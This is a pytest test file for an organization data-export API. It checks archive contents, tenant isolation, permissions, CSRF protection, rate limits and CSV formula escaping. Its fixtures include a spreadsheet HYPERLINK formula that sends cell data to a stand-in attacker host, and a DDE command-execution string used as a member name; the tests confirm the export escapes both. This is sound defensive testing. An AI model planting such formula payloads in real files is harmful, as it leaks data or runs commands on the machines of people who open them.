"""Organization data export: contents, formula safety, permissions and tenant isolation."""

from __future__ import annotations

import csv
import hashlib
import io
import uuid
import zipfile
from datetime import date, timedelta
from decimal import Decimal

import pytest
from fastapi import FastAPI
from sqlalchemy import Engine, text
from sqlalchemy.orm import Session

from almanac.db.models import (
    DemandDaily,
    ForecastRun,
    ForecastValue,
    Recommendation,
    RunSeries,
    Sku,
    Upload,
)
from tests.api.helpers import Browser, create_org, last_email, new_browser, run_jobs, signup, token_from

pytestmark = pytest.mark.db

EVIL_NAME = '=HYPERLINK("http://evil.example/?d="&A1,"Click")'
BASE_FILES = {
    "organization.csv",
    "members.csv",
    "skus.csv",
    "demand_daily.csv",
    "uploads.csv",
    "runs.csv",
    "audit_events.csv",
}


def _org_id(browser: Browser, slug: str) -> uuid.UUID:
    return uuid.UUID(browser.get(f"/api/v1/orgs/{slug}").json()["id"])


def _seed(admin_engine: Engine, org_id: uuid.UUID, prefix: str, *, active_run: bool) -> None:
    """Planning data for one organization, written as the schema owner."""
    with Session(admin_engine) as db:
        upload = Upload(
            id=uuid.uuid4(),
            org_id=org_id,
            kind="sales",
            filename=f"{prefix}-sales.csv",
            content_sha256=hashlib.sha256(prefix.encode()).digest(),
            size_bytes=1234,
            storage_key=f"orgs/{org_id}/uploads/{prefix}.csv",
            status="completed",
            row_count=2,
        )
        plain = Sku(id=uuid.uuid4(), org_id=org_id, code=f"{prefix}-A", name="Mug", unit_cost=Decimal("2.50"))
        evil = Sku(id=uuid.uuid4(), org_id=org_id, code=f"-{prefix}-B", name=EVIL_NAME)
        db.add_all([upload, plain, evil])
        db.flush()
        db.add_all(
            [
                DemandDaily(
                    org_id=org_id,
                    sku_id=plain.id,
                    day=date(2026, 1, 5) + timedelta(days=i),
                    quantity=Decimal(i + 1),
                    revenue=Decimal("-4.00") if i == 0 else None,
                    upload_id=upload.id,
                )
                for i in range(2)
            ]
        )
        old_run = ForecastRun(id=uuid.uuid4(), org_id=org_id, status="failed", config={"h": 13}, error="boom")
        db.add(old_run)
        if active_run:
            run = ForecastRun(
                id=uuid.uuid4(),
                org_id=org_id,
                status="succeeded",
                config={"h": 13},
                is_active=True,
                n_series=1,
            )
            db.add(run)
            db.flush()
            db.add(
                RunSeries(
                    run_id=run.id,
                    sku_id=plain.id,
                    org_id=org_id,
                    demand_class="smooth",
                    history_weeks=52,
                    model="ets",
                )
            )
            db.add_all(
                [
                    ForecastValue(
                        run_id=run.id,
                        sku_id=plain.id,
                        step=step,
                        org_id=org_id,
                        period=date(2026, 2, 2) + timedelta(weeks=step - 1),
                        mean=10.0 + step,
                        quantiles=[5.0, 10.0, 15.0],
                    )
                    for step in (1, 2)
                ]
            )
            db.add(
                Recommendation(
                    run_id=run.id,
                    sku_id=plain.id,
                    org_id=org_id,
                    order_qty=Decimal(24),
                    target_quantile=0.95,
                    inventory_position=Decimal(3),
                    projected_on_hand_at_arrival=-1.0,
                    cover_demand_mean=20.0,
                    cover_demand_target=27.0,
                    stockout_probability=0.4,
                    stockout_probability_without_order=0.6,
                    stockout_probability_before_arrival=0.1,
                    expected_fill_rate=0.9,
                    lead_time_weeks=2,
                    review_period_weeks=1,
                    order_value=Decimal("60.00"),
                    details={"note": "=1+1"},
                )
            )
        db.commit()


def _archive(response: object) -> dict[str, list[dict[str, str]]]:
    content: bytes = response.content  # type: ignore[attr-defined]
    with zipfile.ZipFile(io.BytesIO(content)) as archive:
        assert archive.testzip() is None
        return {
            name: list(csv.DictReader(io.StringIO(archive.read(name).decode("utf-8"), newline="")))
            for name in archive.namelist()
        }


def _join_as(app: FastAPI, owner: Browser, slug: str, email: str, role: str) -> Browser:
    response = owner.post(f"/api/v1/orgs/{slug}/invitations", json={"email": email, "role": role})
    assert response.status_code == 201, response.text
    run_jobs()
    token = token_from(last_email(email))
    member = signup(new_browser(app), email, name="=cmd|' /C calc'!A0")
    assert member.post("/api/v1/invitations/accept", json={"token": token}).status_code == 200
    return member


def test_export_contains_the_organizations_data_and_only_its_data(app: FastAPI, admin_engine: Engine) -> None:
    alice = signup(new_browser(app), "alice@example.com", name="Alice")
    alpha = create_org(alice, "Alpha Goods")
    _join_as(app, alice, alpha, "analyst@example.com", "analyst")
    bob = signup(new_browser(app), "bob@example.com", name="Bob")
    beta = create_org(bob, "Beta Supplies")
    _seed(admin_engine, _org_id(alice, alpha), "alpha", active_run=True)
    _seed(admin_engine, _org_id(bob, beta), "beta", active_run=True)

    response = alice.post(f"/api/v1/orgs/{alpha}/export")
    assert response.status_code == 200, response.text
    assert response.headers["content-type"] == "application/zip"
    assert response.headers["content-disposition"].startswith(f'attachment; filename="almanac-{alpha}-')
    assert response.headers["cache-control"] == "no-store"
    files = _archive(response)
    assert set(files) == BASE_FILES | {"forecasts_active.csv", "recommendations_active.csv"}

    (org,) = files["organization.csv"]
    assert (org["slug"], org["name"], org["plan"]) == (alpha, "Alpha Goods", "free")
    members = {m["email"]: m for m in files["members.csv"]}
    assert set(members) == {"alice@example.com", "analyst@example.com"}
    assert members["alice@example.com"]["role"] == "owner"
    assert members["analyst@example.com"]["name"] == "'=cmd|' /C calc'!A0"
    assert members["analyst@example.com"]["joined"]

    skus = {s["sku"]: s for s in files["skus.csv"]}
    assert set(skus) == {"alpha-A", "'-alpha-B"}
    assert skus["'-alpha-B"]["name"] == "'" + EVIL_NAME
    assert skus["alpha-A"]["unit_cost"] == "2.5000"
    demand = files["demand_daily.csv"]
    assert [(d["date"], d["sku"], d["quantity"], d["revenue"]) for d in demand] == [
        ("2026-01-05", "alpha-A", "1.000", "-4.00"),
        ("2026-01-06", "alpha-A", "2.000", ""),
    ]
    (upload,) = files["uploads.csv"]
    assert upload["filename"] == "alpha-sales.csv"
    assert upload["sha256"] == hashlib.sha256(b"alpha").hexdigest()
    assert sorted(r["status"] for r in files["runs.csv"]) == ["failed", "succeeded"]

    forecasts = files["forecasts_active.csv"]
    assert [(f["sku"], f["step"], f["mean"], f["quantiles"]) for f in forecasts] == [
        ("alpha-A", "1", "11.0", "[5.0,10.0,15.0]"),
        ("alpha-A", "2", "12.0", "[5.0,10.0,15.0]"),
    ]
    (recommendation,) = files["recommendations_active.csv"]
    assert recommendation["sku"] == "alpha-A"
    assert recommendation["model"] == "ets"
    assert recommendation["order_qty"] == "24.000"
    assert recommendation["projected_on_hand_at_arrival"] == "-1.0"

    actions = [e["action"] for e in files["audit_events.csv"]]
    assert "org.created" in actions
    assert "org.exported" in actions

    everything = "".join(str(rows) for rows in files.values())
    assert "beta" not in everything.lower()
    assert "bob@example.com" not in everything


def test_export_without_an_active_run_omits_forecast_files(app: FastAPI, admin_engine: Engine) -> None:
    owner = signup(new_browser(app), "owner@example.com")
    slug = create_org(owner, "Corner Shop")
    _seed(admin_engine, _org_id(owner, slug), "shop", active_run=False)
    files = _archive(owner.post(f"/api/v1/orgs/{slug}/export"))
    assert set(files) == BASE_FILES
    (run,) = files["runs.csv"]
    assert (run["status"], run["is_active"], run["error"]) == ("failed", "false", "boom")


def test_export_needs_manage_settings_and_membership(app: FastAPI, admin_engine: Engine) -> None:
    owner = signup(new_browser(app), "owner@example.com")
    slug = create_org(owner, "Corner Shop")
    analyst = _join_as(app, owner, slug, "analyst@example.com", "analyst")
    denied = analyst.post(f"/api/v1/orgs/{slug}/export")
    assert denied.status_code == 403
    assert denied.json()["error"]["code"] == "forbidden"

    key = owner.post(f"/api/v1/orgs/{slug}/api-keys", json={"name": "sync", "scope": "write"}).json()[
        "secret"
    ]
    machine = new_browser(app).client
    assert (
        machine.post(f"/api/v1/orgs/{slug}/export", headers={"Authorization": f"Bearer {key}"}).status_code
        == 403
    )

    outsider = signup(new_browser(app), "outsider@example.com")
    assert outsider.post(f"/api/v1/orgs/{slug}/export").status_code == 404
    assert new_browser(app).post(f"/api/v1/orgs/{slug}/export").status_code == 401

    with admin_engine.connect() as connection:
        exported = connection.execute(
            text("SELECT count(*) FROM audit_events WHERE action = 'org.exported'")
        ).scalar_one()
    assert exported == 0


def test_exports_are_rate_limited_per_organization(app: FastAPI) -> None:
    owner = signup(new_browser(app), "owner@example.com")
    slug = create_org(owner, "Corner Shop")
    for _ in range(10):
        assert owner.post(f"/api/v1/orgs/{slug}/export").status_code == 200
    limited = owner.post(f"/api/v1/orgs/{slug}/export")
    assert limited.status_code == 429
    assert int(limited.headers["Retry-After"]) > 0


def test_export_is_a_csrf_protected_post(app: FastAPI, admin_engine: Engine) -> None:
    owner = signup(new_browser(app), "owner@example.com")
    slug = create_org(owner, "Corner Shop")
    # A link or top-level navigation from another site (GET, or POST without the CSRF header) does nothing.
    assert owner.get(f"/api/v1/orgs/{slug}/export").status_code == 405
    forged = owner.client.post(f"/api/v1/orgs/{slug}/export")
    assert forged.status_code == 403
    assert forged.json()["error"]["code"] == "forbidden"
    with admin_engine.connect() as connection:
        exported = connection.execute(
            text("SELECT count(*) FROM audit_events WHERE action = 'org.exported'")
        ).scalar_one()
        counted = connection.execute(
            text("SELECT count(*) FROM rate_limit_counters WHERE bucket LIKE 'export-%'")
        ).scalar_one()
    assert (exported, counted) == (0, 0)
    assert owner.post(f"/api/v1/orgs/{slug}/export").status_code == 200


def test_exports_are_rate_limited_per_user_across_organizations(app: FastAPI) -> None:
    owner = signup(new_browser(app), "owner@example.com")
    slugs = [create_org(owner, f"Shop {i}") for i in range(3)]
    for slug in slugs[:2]:
        for _ in range(10):
            assert owner.post(f"/api/v1/orgs/{slug}/export").status_code == 200
    limited = owner.post(f"/api/v1/orgs/{slugs[2]}/export")
    assert limited.status_code == 429
    assert int(limited.headers["Retry-After"]) > 0
    # Another member of that organization still has their own quota.
    other = _join_as(app, owner, slugs[2], "admin@example.com", "admin")
    assert other.post(f"/api/v1/orgs/{slugs[2]}/export").status_code == 200
